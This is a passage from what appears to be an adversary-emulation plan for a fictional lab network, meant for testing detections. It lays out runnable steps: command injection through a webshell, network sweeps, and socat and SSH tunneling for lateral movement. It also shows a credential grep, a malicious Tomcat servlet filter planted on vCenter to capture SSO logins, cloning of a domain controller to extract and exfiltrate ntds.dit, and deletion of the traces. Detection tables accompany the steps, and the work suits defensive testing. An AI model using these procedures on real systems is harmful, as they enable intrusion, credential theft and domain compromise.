    Connection to 10.22.2.100 443 port [tcp/https] succeeded!
    Connection to 10.22.2.103 22 port [tcp/ssh] succeeded!
    Connection to 10.22.2.103 443 port [tcp/https] succeeded!
    -->
    ```

- 📸 Screenshot the following items:
  - 📋 Command output

- ☣️ In your Kali `webshell` bash terminal (not the reverse shell), run the
following command to perform another small port scan, this time on the internal
network to find potential vCenter hosts. Ensure that `brachio (10.22.3.102)` has
ports 22, 443, and 5480 open.

  ```bash
  command=$(echo -n '`bash -c '"'"'set +m; for i in {1..254}; do \(nc -zv -w 3 10.22.3.\$i 22 80 443 5480 2>&1 | grep "succeeded"\) & done; wait'"'"'`' | base64 -w 1000)
  proxychains4 -q -f /etc/proxy-det-scen-2.conf curl http://10.22.2.101:8080/cgi-enabled/cgi-bin/debug?debugid=$command
  ```

  - ***Expected Output***

    ```text
    <!DOCTYPE html>
    
    <html><body><p>debugger</p></body>
    
    </html>
    <!--
    Connection to 10.22.3.102 22 port [tcp/ssh] succeeded!
    Connection to 10.22.3.102 443 port [tcp/https] succeeded!
    Connection to 10.22.3.102 5480 port [tcp/*] succeeded!
    -->
    ```

- ☣️ In your Kali `webshell` bash terminal (not the reverse shell), run the
following command to set up a socat TCP proxy between the edge device port 8888
and the vCenter host `brachio (10.22.3.102)` port 22.

  ```bash
  command=$(echo -n '`bash -c '"'"'socat TCP-LISTEN:8888,reuseaddr,fork TCP:10.22.3.102:22 &'"'"'`' | base64 -w 1000)
  proxychains4 -q -f /etc/proxy-det-scen-2.conf curl http://10.22.2.101:8080/cgi-enabled/cgi-bin/debug?debugid=$command --max-time 2
  ```

  - ***Expected Output***

    ```text
    curl: (28) Operation timed out after 2002 milliseconds with 0 bytes received
    ```

- ☣️ In your Kali machine, open a new bash terminal and label it as `vcenter ssh`.
Run the following command to SSH into the vCenter host as `jhammond` using the
previously established tunnel.

  | Destination | Username | Password
  |  - | - | -
  | `10.22.2.101:8888` | jhammond | Marble-Notebook

  ```bash
  proxychains4 -q -f /etc/proxy-det-scen-2.conf ssh -p 8888 jhammond@10.22.2.101
  ```

- 📸 Screenshot the following items:
  - 📋 Command output

- 🕑 Record the timestamp

### Reference Tables

| Tactic | Technique ID | Technique Name | Platform | Detection Criteria | Category | Red Team Activity | Hosts | Users | Source Code Links | Relevant CTI Reports
|  - | - | - | - | - | - | - | - | - | - | -
| Discovery | T1016 | System Network Configuration Discovery | Linux | Apache Tomcat executes `ip a` | Low | Adversary executes `ip a` using the webshell to discover the local IP addresses | giantsloth (10.22.2.101) | tomcat | - | -
| Discovery | T1018 | Remote System Discovery | Linux | Apache Tomcat executes repeated `nc` commands across the local network | Low | Adversary executes `nc` using the webshell to find hosts with certain ports open | giantsloth (10.22.2.101), brachio (10.22.3.102) | tomcat | - | [4]
| Discovery | T1046 | Network Service Discovery | Linux | Apache Tomcat executes `nc -zv -w 3 10.22.3.102 22 80 443 5480` to look for open ports on brachio (10.22.3.102) | Low | Apache Tomcat executes `nc -zv 10.22.3.102 22 80 443 5480` to look for open ports on brachio (10.22.3.102) | giantsloth (10.22.2.101), brachio (10.22.3.102) | tomcat | - | [4]
| Command and Control | T1090.001 | Proxy: Internal Proxy | Linux | Apache Tomcat executes `socat TCP-LISTEN:8888,reuseaddr,fork TCP:10.22.3.102:22` | Critical | Adversary establishes a TCP proxy between the edge device and vCenter host. | giantsloth (10.22.2.101), brachio (10.22.3.102) | tomcat | - | [4], [7]
| Initial Access | T1078.003 | Valid Accounts: Local Accounts | Linux | Adversary SSHes into `brachio (10.22.3.102)` as `jhammond` | Medium | Adversary SSHes into `brachio (10.22.3.102)` as `jhammond` | brachio (10.22.3.102) | jhammond | - | [4], [7]
| Lateral Movement | T1021.004 | Remote Services: SSH | Linux | Adversary SSHes into `brachio (10.22.3.102)` as `jhammond` | High | Adversary SSHes into `brachio (10.22.3.102)` as `jhammond` | brachio (10.22.3.102), giantsloth (10.22.2.101) | jhammond | - | [4], [7], [9]
| Command and Control | T1090.001 | Proxy: Internal Proxy | Linux | SSH connection to `brachio (10.22.3.102)` goes through proxy established on `giantsloth (10.22.2.101)`. | Critical | SSH connection to `brachio (10.22.3.102)` goes through proxy established on `giantsloth (10.22.2.101)`. | giantsloth (10.22.2.101), brachio (10.22.3.102) | jhammond | - | [4], [7]

## Step 4 - Discovery and Lateral Movement

### Voice Track

Once the adversary has SSH access to the EC2 instance hosting the vCenter VMs,
they discover the ESXi and vCenter server appliance VMs running on the EC2 Linux
instance, as well as locally stored SSH credentials and access instructions to
laterally move to the VMs. The adversary connects to the ESXi VM via SSH to
enumerate information about the vCenter server appliance VM, and then connects
to the vCenter server appliance through SSH from the EC2 instance.

### Procedures

- ☣️ In the SSH session to the vCenter Linux host, run the following command to
elevate to a root bash shell via sudo.

  ```bash
  sudo bash
  ```

  - ***Expected Output***

    ```text
    root@brachio:/home/jhammond#
    ```

- ☣️ In the elevated bash shell, run the following command to enumerate the
listening ports and their processes.

  ```bash
  ss -ltnp
  ```

  - ***Expected Output***

    ```text
    State          Recv-Q         Send-Q                      Local Address:Port                 Peer Address:Port        Process                                                          
    LISTEN         0              1                                 0.0.0.0:5901                      0.0.0.0:*            users:(("qemu-system-x86",pid=2515,fd=39))                      
    LISTEN         0              4096                              0.0.0.0:22                        0.0.0.0:*            users:(("sshd",pid=3728,fd=3),("systemd",pid=1,fd=128))         
    LISTEN         0              128                             127.0.0.1:8089                      0.0.0.0:*            users:(("splunkd",pid=2235,fd=4))                               
    LISTEN         0              32                          192.168.122.1:53                        0.0.0.0:*            users:(("dnsmasq",pid=2316,fd=6))                               
    LISTEN         0              4096                                    *:9090                            *:*            users:(("systemd",pid=1,fd=322))                                
    LISTEN         0              2                                       *:3389                            *:*            users:(("xrdp",pid=2274,fd=11))                                 
    LISTEN         0              4096                                 [::]:22                           [::]:*            users:(("sshd",pid=3728,fd=4),("systemd",pid=1,fd=129))         
    LISTEN         0              2                      [::ffff:127.0.0.1]:3350                            *:*            users:(("xrdp-sesman",pid=2208,fd=13))
    ```

- ☣️ In the SSH session, run the following command to enumerate virtual machines
managed by the current Linux host.

  ```bash
  virsh list --all
  ```

  - ***Expected Output***

    ```text
     Id   Name     State
    ------------------------
     1    esxi01   running
    ```

- ☣️ In the SSH session, run the following command to discover the IP address of
the ESXi VM.

  ```bash
  virsh domifaddr esxi01
  ```

  - ***Expected Output***

    ```text
     Name       MAC address          Protocol     Address
    -------------------------------------------------------------------------------
     vnet0      52:54:00:40:85:23    ipv4         192.168.122.245/24
    ```

- ☣️ In the SSH session, run the following command to execute a `grep` command to
search for credentials. Verify that `vcenter_access_instructions.md` appears in
the output.

  ```bash
  grep -rEi "user|password|pwd|passwd|secret|credential|creds" --include=\*.{env,config,json,txt,yml,md,sh} /home/jhammond 2>/dev/null
  ```

  - ***Expected Output***

    ```text
    /home/jhammond/vcenter_access_instructions.md:credentials - root:ATT&CKevals1
    ```

- 📸 Screenshot the following items:
  - 📋 Command output

- ☣️ In the SSH session, run the following command to read the file contents for
the discovered credentials file. Confirm the vCenter and ESXi VMs and access
instructions and credentials appear in the output.

  ```bash
  cat /home/jhammond/vcenter_access_instructions.md
  ```

  - ***Expected Output***

    ```text
    # vCenter Access Notes
    
    ## Access ESXi VM
    To access the ESXi VM at 192.168.122.245, use the SSH key at /home/ubuntu/.ssh/esxi_autostart to ssh as root
    
    ## Access Server Appliance
    TODO - document server appliance IP
    credentials - root:ATT&CKevals1
    ```

- 📸 Screenshot the following items:
  - 📋 Command output

- ☣️ In the SSH session, run the following command to SSH to the ESXi VM.

  ```bash
  ssh -i /home/ubuntu/.ssh/esxi_autostart root@192.168.122.245
  ```

- ☣️ In the SSH session to the ESXi host, run the following command to enumerate
the virtual machines running on ESXi

  ```bash
  vim-cmd vmsvc/getallvms
  ```

  - ***Expected Output***

    ```text
    Vmid     Name                      File                          Guest OS          Version             Annotation           
    1      vcenter01   [datastore1] vcenter01/vcenter01.vmx   other3xLinux64Guest      vmx-10    VMware vCenter Server Appliance
    2      ADDC        [datastore1] ADDC/ADDC.vmx             windows2019srv_64Guest   vmx-20 
    ```

- ☣️ In the SSH session to the ESXi host, run the following command to enumerate
information about the vCenter server appliance VM. Ensure that the IP address
`192.168.122.66` is returned in the output

  ```bash
  vim-cmd vmsvc/get.guest 1
  ```

  - ***Expected Output***

    ```text
    Guest information:
    
    (vim.vm.GuestInfo) {
       toolsStatus = "toolsOk", 
       toolsVersionStatus = "guestToolsUnmanaged", 
       toolsVersionStatus2 = "guestToolsUnmanaged", 
       toolsRunningStatus = "guestToolsRunning", 
       toolsVersion = "12320", 
       toolsInstallType = "guestToolsTypeOpenVMTools", 
       toolsUpdateStatus = (vim.vm.GuestInfo.ToolsUpdateStatus) null, 
       guestId = "vmwarePhoton64Guest", 
       guestFamily = "linuxGuest", 
       guestFullName = "VMware Photon OS (64-bit)", 
       guestDetailedData = <unset>, 
       hostName = "vcenter.islanublar.net", 
       ipAddress = "192.168.122.66", 
    ...
    ```

- ☣️ Exit out of the SSH session to the ESXi guest VM

  ```bash
  exit
  ```

- ☣️ Once back in the SSH session to the EC2 host, run the following command to
SSH to the vCenter server appliance guest VM.

  | Destination | Username | Password
  |  - | - | -
  | `192.168.122.66` | root | ATT&CKevals1

  ```bash
  ssh root@192.168.122.66
  ```

- ☣️ In your SSH session to the vCenter server appliance, run the following
command to discover the vCenter version.

  ```bash
  vpxd -v
  ```

  - ***Expected Output***

    ```text
    VMware VirtualCenter 8.0.2 build-22385739
    ```

### Reference Tables

| Tactic | Technique ID | Technique Name | Platform | Detection Criteria | Category | Red Team Activity | Hosts | Users | Source Code Links | Relevant CTI Reports
|  - | - | - | - | - | - | - | - | - | - | -
| Privilege Escalation | T1548.003 | Abuse Elevation Control Mechanism: Sudo and Sudo Caching | Linux | `jhammond` elevates to a `root` bash shell via `sudo bash` | Medium | Adversary opens elevated bash shell via sudo | brachio (10.22.3.102) | root, jhammond | - | [2]
| Execution | T1059.004 | Command and Scripting Interpreter: Unix Shell | Linux | `jhammond` runs bash commands | Medium | Adversary runs bash commands | brachio (10.22.3.102) | root, jhammond | - | [2], [7], [9]
| Discovery | T1049 | System Network Connections Discovery | Linux | `root` executes `ss -ltnp` | Low | Adversary enumerates listening ports via `ss -ltnp` | brachio (10.22.3.102) | root | - | -
| Discovery | T1673 | Virtual Machine Discovery | Linux | `root` enumerates guest VMs using the `virsh list --all` command | Low | Adversary enumerates guest VMs | brachio (10.22.3.102) | root | - | [2], [7], [9]
| Discovery | T1016 | System Network Configuration Discovery | Linux | `root` discovers the ESXi VM IP address using the `virsh domifaddr esxi01` command | Low | Adversary discovers ESXi VM IP address | brachio (10.22.3.102) | root | - | [2], [7], [9]
| Credential Access | T1552.001 | Unsecured Credentials: Credentials In Files | Linux | `root` executes `grep -rEi "user\|password\|pwd\|passwd\|secret\|credential\|creds" --include=\\*.{env,config,json,txt,yml,md,sh} /home` | High | Adversary searches for credentials in files | brachio (10.22.3.102) | root | - | [9]
| Credential Access | T1552.001 | Unsecured Credentials: Credentials In Files | Linux | `root` executes `cat /home/jhammond/vcenter_access_instructions.md` | High | Adversary reads discovered local file containing credentials | brachio (10.22.3.102) | root | - | [9]
| Lateral Movement | T1021.004 | Remote Services: SSH | Linux, ESXi | `root` logs into `esxi01 (192.168.122.245)` via SSH from `brachio (10.22.3.102)` | High | Adversary SSHes into ESXi host | brachio (10.22.3.102), esxi01 (192.168.122.245) | root | - | [2], [7], [9]
| Discovery | T1673 | Virtual Machine Discovery | ESXi | `root` enumerates ESXi guest VMs using the `vim-cmd vmsvc/getallvms` command | Low | Adversary enumerates ESXi guest VMs | esxi01 (192.168.122.245) | root | - | [2], [7], [9]
| Discovery | T1673 | Virtual Machine Discovery | ESXi | `root` enumerates the vCenter server appliance VM details using the `vim-cmd vmsvc/get.guest 1` command | Low | Adversary enumerates details on the vCenter server appliance VM | esxi01 (192.168.122.245) | root | - | [2], [7], [9]
| Lateral Movement | T1021.004 | Remote Services: SSH | Linux, ESXi | `root` logs into `vcenter.islanublar.net (192.168.122.66)` via SSH from `brachio (10.22.3.102)` | High | Adversary SSHes into vCenter server appliance VM | brachio (10.22.3.102), vcenter.islanublar.net (192.168.122.66) | root | - | [2], [7], [9]
| Discovery | T1518 | Software Discovery | Linux | Adversary uses the `vpxd -v` command to discover the vCenter version | Low | Adversary discovers the vCenter version | vcenter.islanublar.net (192.168.122.66) | root | - | [2], [7], [9]

## Step 5 - Credential Access

### Voice Track

Once the adversary has SSH access to the vCenter server appliance VM, the
adversary uses the existing TCP proxy to create an SSH tunnel to the vCenter
server appliance `vcenter.islanublar.net (192.168.122.66)` through the EC2
instance `brachio (10.22.3.102)`. The adversary uses this SSH tunnel to transfer
a malicious servlet filter to the Apache Tomcat instance that is running
vSphere, and the adversary then installs the filter by editing Tomcat
configurations and restarting the vCenter Secure Token Service. This malicious
filter will sniff HTTP POST requests to `/web/saml2/sso/*` and decode the
`CastleAuthentication` parameter in the request body to obtain vSphere client
web login credentials. Afterwards, the legitimate user `agrant` logs into
vSphere as part of their normal business activity, and the adversary captures
their credentials and uses them to gain privileged access to vSphere.

### Procedures

- ☣️ In Kali, open a new bash terminal and name it `vCenter SSH tunnel`. In this
terminal, run the following command to create an SSH tunnel through the vCenter
EC2 host `brachio (10.22.3.102)` and connecting to the remote internal target
vCenter server appliance `vcenter.islanublar.net (192.168.122.66)` port 22,
using the existing proxy on the edge device.

  | Destination | Username | Password
  |  - | - | -
  | `10.22.2.101:8888` | jhammond | Marble-Notebook

  ```bash
  proxychains4 -q -f /etc/proxy-det-scen-2.conf ssh -p 8888 -f -N -L 8022:192.168.122.66:22 jhammond@10.22.2.101
  ```

- ☣️ Return to your SSH session to the vCenter server appliance VM and run the
following command to find the Apache Tomcat installation on the vCenter server
appliance and the appropriate file location to place the malicious servlet
filter.

  ```bash
  ls -alR /var/lib/sso/webapps/ROOT/WEB-INF
  ```

  - ***Expected Output***

    ```text
    /var/lib/sso/webapps/ROOT/WEB-INF:
    total 160
    drwxr-xr-x 7 sts lwis  4096 May 26 21:41 .
    drwxr-xr-x 5 sts lwis  4096 Mar 31 14:41 ..
    -rw-r--r-- 1 sts lwis  6644 Sep  5  2023 activedirectory-context.xml
    drwxr-xr-x 2 sts lwis  4096 Mar 31 14:41 classes
    -rw-r--r-- 1 sts lwis  2741 Sep  5  2023 common-context.xml
    -rw-r--r-- 1 sts lwis  6644 Sep  5  2023 idp-provision-context.xml
    drwxr-xr-x 2 sts lwis 12288 May 26 21:41 lib
    drwxr-xr-x 4 sts lwis  4096 Mar 31 14:41 spring
    -rw-r--r-- 1 sts lwis  8595 Sep  5  2023 sso-admin-context.xml
    -rw-r--r-- 1 sts lwis 13547 Sep  5  2023 sso-common-context.xml
    -rw-r--r-- 1 sts lwis  1806 Sep  5  2023 sso-groupcheck-context.xml
    -rw-r--r-- 1 sts lwis  1373 Sep  5  2023 sso-sameserver-context.xml
    -rw-r--r-- 1 sts lwis  1421 Sep  5  2023 sts-context.xml
    -rw-r--r-- 1 sts lwis   527 Sep  5  2023 sun-jaxws.xml
    -rw-r--r-- 1 sts lwis  5003 Sep  5  2023 svcaccountmgmt-context.xml
    -rw-r--r-- 1 sts lwis 10411 Sep  5  2023 tokenservice-context.xml
    -rw-r--r-- 1 sts lwis 15873 Sep  5  2023 tomcat-ls.xml
    -rw-r--r-- 1 sts lwis   527 Sep  5  2023 urlrewrite.xml
    drwxr-xr-x 2 sts lwis  4096 Mar 31 14:41 views
    -rw-r--r-- 1 sts lwis  1227 Sep  5  2023 web-habackup.xml
    -rw-r--r-- 1 sts lwis 15963 May 26 21:41 web.xml
    drwxr-xr-x 3 sts lwis  4096 Mar 31 14:41 wsdl
    
    /var/lib/sso/webapps/ROOT/WEB-INF/classes:
    total 28
    drwxr-xr-x 2 sts lwis  4096 Mar 31 14:41 .
    drwxr-xr-x 7 sts lwis  4096 May 26 21:41 ..
    -rw-r--r-- 1 sts lwis 13420 Sep  5  2023 log4j2.xml
    -rw-r--r-- 1 sts lwis  2779 Sep  5  2023 stsApplicationContext.xml
    
    /var/lib/sso/webapps/ROOT/WEB-INF/lib:
    total 74604
    drwxr-xr-x 2 sts lwis   12288 May 26 21:41 .
    drwxr-xr-x 7 sts lwis    4096 May 26 21:41 ..
    -rw-r--r-- 1 sts lwis   29904 Sep  5  2023 accessors-smart-2.4.9.jar
    ...
    ```

- ☣️ In your `vcenter ssh tunnel` terminal tab, run the following command to
transfer the malicious servlet filter to the vCenter server appliance VM over
SCP, using the previously established SSH tunnel.

  | Destination | Username | Password
  |  - | - | -
  | `localhost:8022` | root | ATT&CKevals1

  ```bash
  scp -P 8022 /opt/kalidev/armory_castle/Resources/payloads/SsoDebuggerFilter.jar root@localhost:/var/lib/sso/webapps/ROOT/WEB-INF/lib/
  ```

  - ***Expected Output***

    ```text
    ** WARNING: connection is not using a post-quantum key exchange algorithm.
    ** This session may be vulnerable to "store now, decrypt later" attacks.
    ** The server may need to be upgraded. See https://openssh.com/pq.html
    
    VMware vCenter Server 8.0.2.00000
    
    Type: vCenter Server with an embedded Platform Services Controller
    
    (root@localhost) Password:
    SsoDebuggerFilter.jar                100% 1804   618.0KB/s   00:00
    ```

- ☣️ In your SSH session to the vCenter server appliance, run the following
command to edit the `web.xml` file for the Tomcat application to install the
malicious servlet filter.

  ```bash
  sed -i -e 's!</web-app>!<filter><filter-name>SsoDebuggerFilter</filter-name><filter-class>com.vcenterutil.SsoDebuggerFilter</filter-class></filter><filter-mapping><filter-name>SsoDebuggerFilter</filter-name><url-pattern>/websso/SAML2/SSO/*</url-pattern></filter-mapping></web-app>!' /var/lib/sso/webapps/ROOT/WEB-INF/web.xml
  ```

- ☣️ In your SSH session to the vCenter server appliance, run the following
command to restart the vCenter Secure Token Service. Wait for the command to
finish.

  ```bash
  vmon-cli --restart sts
  ```

  - ***Expected Output***

    ```text
    Completed Restart service request.
    ```

- 🕑 Record the timestamp

- Switch to the jumpbox and open Edge.

- Browse to the SSO URL `https://sso.islanublar.net/` and log in as `agrant`

  | Destination | Username | Password
  |  - | - | -
  | `https://sso.islanublar.net/` | agrant | Prism-Orchard

- When prompted for the MFA token, switch to the existing Kali RDP session and
open a new terminal window and label it `totp cli`. Execute the TOTP CLI utility
to generate a new token using the following command, entering the following
password when prompted. Copy the OTP and paste it into the SSO portal, then
click Continue.

  | Password
  |  -
  | Dreamland-Gondola

  ```bash
  totp-cli generate detsso agrant
  ```

  - ***Expected Output***

    ```text
    Password: ***
    ######
    ```

- In the SSO dashboard, open the Guacamole application in a new tab and click the
Linux workstation `hippodraco` to RDP into it. When prompted, provide the
following credentials.

  | Destination | Username | Password
  |  - | - | -
  | hippodraco | agrant | Prism-Orchard

- From your Guacamole session to the workstation, open up Firefox by going to
Applications > Internet > Firefox Web Browser, and browse to the vSphere login
portal at `https://vcenter.islanublar.net` (use the Guacamole clipboard
functionality if needed). Advance through any security warnings. Click `Launch
vsphere client` and sign in as `agrant`.

  | Destination | Username | Password
  |  - | - | -
  | `https://vcenter.islanublar.net` | agrant | Prism-Orchard

- ☣️ Return to Kali and to your SSH session to the vCenter server appliance VM.
Run the following command to view the credentials captured by the malicious
servlet filter and written to disk in the Apache Tomcat logs. Confirm that the
credentials for `agrant` appear, around the bottom of the output

  ```bash
  grep -a '\[SsoDebuggerFilter\] ' /storage/log/vmware/sso/tomcat/localhost.log
  ```

  - ***Expected Output***

    ```text
    2026-06-30T15:44:58.497Z INFO org.apache.catalina.core.ContainerBase.[Catalina].[localhost].[/] [SsoDebuggerFilter] Initialized
    2026-06-30T15:58:23.505Z INFO org.apache.catalina.core.ContainerBase.[Catalina].[localhost].[/] [SsoDebuggerFilter] agrant:Prism-Orchard
    ```

- ☣️ In your Kali `webshell` bash terminal (not the reverse shell), run the
following command to set up a socat TCP proxy between the edge device's port
10443 and the vCenter EC2 Linux host `brachio (10.22.3.102)` port 443.

  ```bash
  command=$(echo -n '`bash -c '"'"'socat TCP-LISTEN:10443,reuseaddr,fork TCP:10.22.3.102:443 &'"'"'`' | base64 -w 1000)
  proxychains4 -q -f /etc/proxy-det-scen-2.conf curl http://10.22.2.101:8080/cgi-enabled/cgi-bin/debug?debugid=$command --max-time 2
  ```

  - ***Expected Output***

    ```text
    curl: (28) Operation timed out after 2002 milliseconds with 0 bytes received
    ```

- In a new Kali bash terminal, run the following command to create a local TCP
tunnel to link local port 443 to `10.22.2.101:10443`.

  ```bash
  proxychains4 -q -f /etc/proxy-det-scen-2.conf socat TCP-LISTEN:443,reuseaddr,fork TCP:10.22.2.101:10443 &
  ```

- In same bash terminal, run the following command to add `vcenter.islanublar.net`
to the Kali `/etc/hosts/` file.

  | Password
  |  -
  | Atrocious-Cathedral

  ```bash
  sudo bash -c 'echo "127.0.0.1 vcenter.islanublar.net" >> /etc/hosts'
  ```

- ☣️ In Kali, open Firefox and browse to `https://vcenter.islanublar.net`. Click
`Launch vsphere client` and log in using the discovered vSphere user
credentials.

  | Destination | Username | Password
  |  - | - | -
  | `https://vcenter.islanublar.net` | agrant | Prism-Orchard

- 🕑 Record the timestamp

### Reference Tables

| Tactic | Technique ID | Technique Name | Platform | Detection Criteria | Category | Red Team Activity | Hosts | Users | Source Code Links | Relevant CTI Reports
|  - | - | - | - | - | - | - | - | - | - | -
| Command and Control | T1572 | Protocol Tunneling | Linux | SSH tunnel established between attacker machine port 8022 and `vcenter.islanublar.net (192.168.122.66)` port 22, through the vCenter EC2 host `brachio (10.22.3.102)`. | Critical | Adversary creates an SSH tunnel between attacker machine port 8022 and `vcenter.islanublar.net (192.168.122.66)` port 22, through `brachio (10.22.3.102)`. | vcenter.islanublar.net (192.168.122.66), brachio (10.22.3.102) | jhammond | - | [2], [7], [9]
| Discovery | T1083 | File and Directory Discovery | Linux | Adversary enumerates contents of the `/var/lib/sso/webapps/ROOT/WEB-INF` directory using the `ls` command. | Low | Adversary enumerates contents of the `/var/lib/sso/webapps/ROOT/WEB-INF` directory | vcenter.islanublar.net (192.168.122.66) | root | - | [7], [9]
| Command and Control | T1105 | Ingress Tool Transfer | Linux | Malicious Apache Tomcat servlet filter saved to `/tmp/SsoDebuggerFilter.jar` on `vcenter.islanublar.net (192.168.122.66)` through SCP using the SSH tunnel through `brachio (10.22.3.102)` | Critical | Adversary transfers malicious servlet filter to `/tmp/SsoDebuggerFilter.jar` on `brachio (10.22.3.102)` through SCP using the SSH tunnel through `brachio (10.22.3.102)` | brachio (10.22.3.102), giantsloth (10.22.2.101), vcenter.islanublar.net (192.168.122.66) | root | - | [7], [9]
| Credential Access | T1505 | Server Software Component | Linux | `/var/lib/sso/webapps/ROOT/WEB-INF/web.xml` was edited to install the malicious servlet filter `SsoDebuggerFilter` | High | Adversary edits `/var/lib/sso/webapps/ROOT/WEB-INF/web.xml` to install their malicious servlet filter | vcenter.islanublar.net (192.168.122.66) | root | - | [7], [9]
| Impact | T1489 | Service Stop | Linux | Adversary restarts the vCenter Secure Token Service using the `vmon-cli --restart sts` command. | Medium | Adversary restarts the vCenter Secure Token Service | vcenter.islanublar.net (192.168.122.66) | root | - | -
| Credential Access | T1505 | Server Software Component | Linux | Apache Tomcat vCenter Secure Token Service loaded the malicious servlet filter on restart | High | Adversary restarts the vCenter Secure Token Service to apply the malicious servlet filter | vcenter.islanublar.net (192.168.122.66) | root | - | [7], [9]
| Credential Access | T1505 | Server Software Component | Linux | Apache Tomcat malicious servlet filter captures legitimate credentials for  `agrant` | High | Adversary's malicious servlet filter captures legitimate credentials for  `agrant` | vcenter.islanublar.net (192.168.122.66) | root | - | [7], [9]
| Command and Control | T1090.001 | Proxy: Internal Proxy | Linux | Apache Tomcat executes `socat TCP-LISTEN:10443,reuseaddr,fork TCP:10.22.3.102:443` | Critical | Adversary establishes a TCP proxy between the edge device and vCenter EC2 host. | giantsloth (10.22.2.101), brachio (10.22.3.102) | tomcat | - | [2], [7], [9]
| Defense Evasion | T1078.002 | Valid Accounts: Domain Accounts | Linux | `agrant` logs into vSphere console | High | Adversary logs into vSphere console as `agrant`. | giantsloth (10.22.2.101), brachio (10.22.3.102), vcenter.islanublar.net (192.168.122.66) | agrant | - | [2], [4], [9]
| Command and Control | T1090.001 | Proxy: Internal Proxy | Linux | HTTPS connection to `brachio (10.22.3.102)` port 443 goes through proxy established on `giantsloth (10.22.2.101)` port 10443. | Critical | HTTPS connection to `brachio (10.22.3.102)` goes through proxy established on `giantsloth (10.22.2.101)`. | giantsloth (10.22.2.101), brachio (10.22.3.102) | tomcat | - | [2], [7], [9]

## Step 6 - Credential Access & Exfiltration

### Voice Track

Once the adversary has GUI access to vCenter through vSphere, they discover an
AD Domain Controller virtual machine and create an offline clone of it. They
then create a temporary Linux VM called `vami` within vCenter and mount the
cloned VM's drive to it. Using the mounted drive, the adversary creates a zip
archive of the `ntds.dit` and SYSTEM registry hive. The adversary then transfers
the archive from the temporary VM to the vCenter server appliance, and then
exfiltrates it via SCP from the vCenter server appliance to attacker controlled
infrastructure, using the previously established SSH tunnels and socat TCP
proxy. Finally, the adversary deletes the zip archive on the vCenter server
appliance, the domain controller VM clone, and the newly created Linux VM.

### Procedures

- ☣️ In your vCenter GUI window, browse to the VMs under `localhost` -> Datacenter
-> `192.168.122.245` and confirm that the domain controller VM `ADDC` is there.

- ☣️ Right click on the domain controller VM and click `Clone` -> `Clone to
Virtual Machine`. Name the clone `ADDC Dev`. Keep the location as `localhost` ->
Datacenter. Click next.

- ☣️ Select `192.168.122.245` as the compute resource. Click next.

- ☣️ Select `datastore1` for storage. Click next.

- ☣️ Leave further clone options unchecked. Click next and then click Finish. Wait
for the cloning process to finish (warning: this can easily take over half an
hour, so plan accordingly).

- ☣️ Right click on the newly cloned `ADDC Dev` VM and click `Edit Settings`.
Click the three-dot menu to the right of `Hard Disk 1` and select `Remove
Device`. DO NOT select the option that deletes/removes data. Click OK to apply.

- ☣️ In the UI, create a new Linux VM by right-clicking on `192.168.122.245` in
the left menu and select `New Virtual Machine`. Select `Create a new virtual
machine` and click Next.

- ☣️ Name the VM `Linux Dev`. Keep the location as `localhost` -> Datacenter.
Click next.

- ☣️ Keep `192.168.122.245` selected as the compute resource. Click next.

- ☣️ Select `datastore1` for storage. Click next.

- ☣️ Keep compatibility selected as `ESXi 8.0 and later`. Click next.

- ☣️ Select Linux as the Guest OS and `Ubuntu Linux 64-bit` as the Guest OS
Version. Click Next.

- ☣️ Under hardware settings, select Datastore ISO file for `New CD/DVD Drive`.
Browse to `datastore1` -> `isos` -> ` ubuntu-26.04-live-server-amd64.iso` and
select Ok. In the `New CD/DVD Drive` box, check the `Connect At Power On` box.
Click next and then click Finish.

- ☣️ Start the Linux VM and launch the web console. Press enter for `Try or
Install Ubuntu Server`. Set English as the language by pressing Enter. Note that
the up and down arrow keys do not work as intended, and you will have to use Tab
and Shift+Tab to move down and up, respectively.

- ☣️ Accept default options until you get to disk selection (during the mirror
configuration, wait for the mirror tests to finish before pressing enter for
`Done`). Select the 25G `/dev/sda` disk, as this is the disk provisioned for the
Linux VM. Select Done, Done, Continue.

- ☣️ Set name to `linux`, server name to `vami`, username to `vami`, and password
as `v4m1user!`

- ☣️ Skip ubuntu pro, but make sure to install openssh server. Skip other
snap-ins. Wait for system to finish installing and then select Reboot Now. When
requested to remove the installation medium, press ENTER without adjusting
settings.

- ☣️ In the vSphere UI, open the new Linux VM settings and select Edit Settings.
Click Add New Device and select Existing Hard Disk. In the datastore browser,
navigate to `datastore1` -> `ADDC Dev` and select the `ADDC Dev.vmdk` drive that
was just detached from the cloned VM. Click OK to apply and then OK again to
update the settings.

- ☣️ Return to the Linux VM web console and login into the Linux machine using the
previously established credentials. Once in the shell terminal, run the
following command to elevate to `root`

  | Destination | Username | Password
  |  - | - | -
  | `vami` | vami | v4m1user!

  ```bash
  sudo bash
  ```

- ☣️ In the elevated terminal, run the following commands to mount the attached
secondary drive (note, you may have to type the commands one at a time manually
if copy-paste does not work through the web console). Make sure the `fdisk`
command shows `/dev/sdb3/ as having over 120G of Microsoft basic data.

  ```bash
  fdisk -l
  mkdir -p /mnt/dev
  mount -r /dev/sdb3 /mnt/dev
  ```

- ☣️ In the same bash terminal, run the following command to find the path to the
`ntds.dit` file. Ensure `/mnt/dev/Windows/NTDS/ntds.dit` appears.

  ```bash
  find /mnt/dev -iname ntds.dit 2>/dev/null
  ```

  - ***Expected Output***

    ```text
    /mnt/dev/Windows/NTDS/ntds.dit
    ...
    ```

- ☣️ In the same bash terminal, run the following commands one at a time to
install zip and zip up the `ntds.dit` file and SYSTEM hive.

  ```bash
  apt install -y zip
  zip -P m4g1cw0rd /tmp/testing.zip /mnt/dev/Windows/NTDS/ntds.dit /mnt/dev/Windows/System32/config/SYSTEM
  ```

  - ***Expected Output***

    ```text
      adding: /tmp/testing.zip /mnt/dev/Windows/NTDS/ntds.dit (deflated 90%)
      adding: /mnt/dev/Windows/System32/config/SYSTEM (deflated 82%)
    ```

- ☣️ In the same bash terminal, run the following command to transfer the zip
archive from the Linux guest VM to the vCenter server appliance over SCP.

  | Destination | Username | Password
  |  - | - | -
  | `192.168.122.66` | root | ATT&CKevals1

  ```bash
  scp /tmp/testing.zip root@192.168.122.66:/tmp/testing.zip
  ```

- ☣️ In your Kali machine, open a new bash terminal and run the following command
to exfiltrate the zip archive from the vCenter server appliance via SCP using
the previously established SSH tunnel.

  | Destination | Username | Password
  |  - | - | -
  | `localhost:8022` | root | ATT&CKevals1

  ```bash
  cd /home/op1
  scp -P 8022 root@localhost:/tmp/testing.zip ./
  ```

- ☣️ In the vCenter UI, power off the newly created Linux VM by right clicking and
selecting `Power` > `Power Off`.

- ☣️ Once powered off, delete the newly created Linux VM by right clicking and
selecting `Delete from disk`.

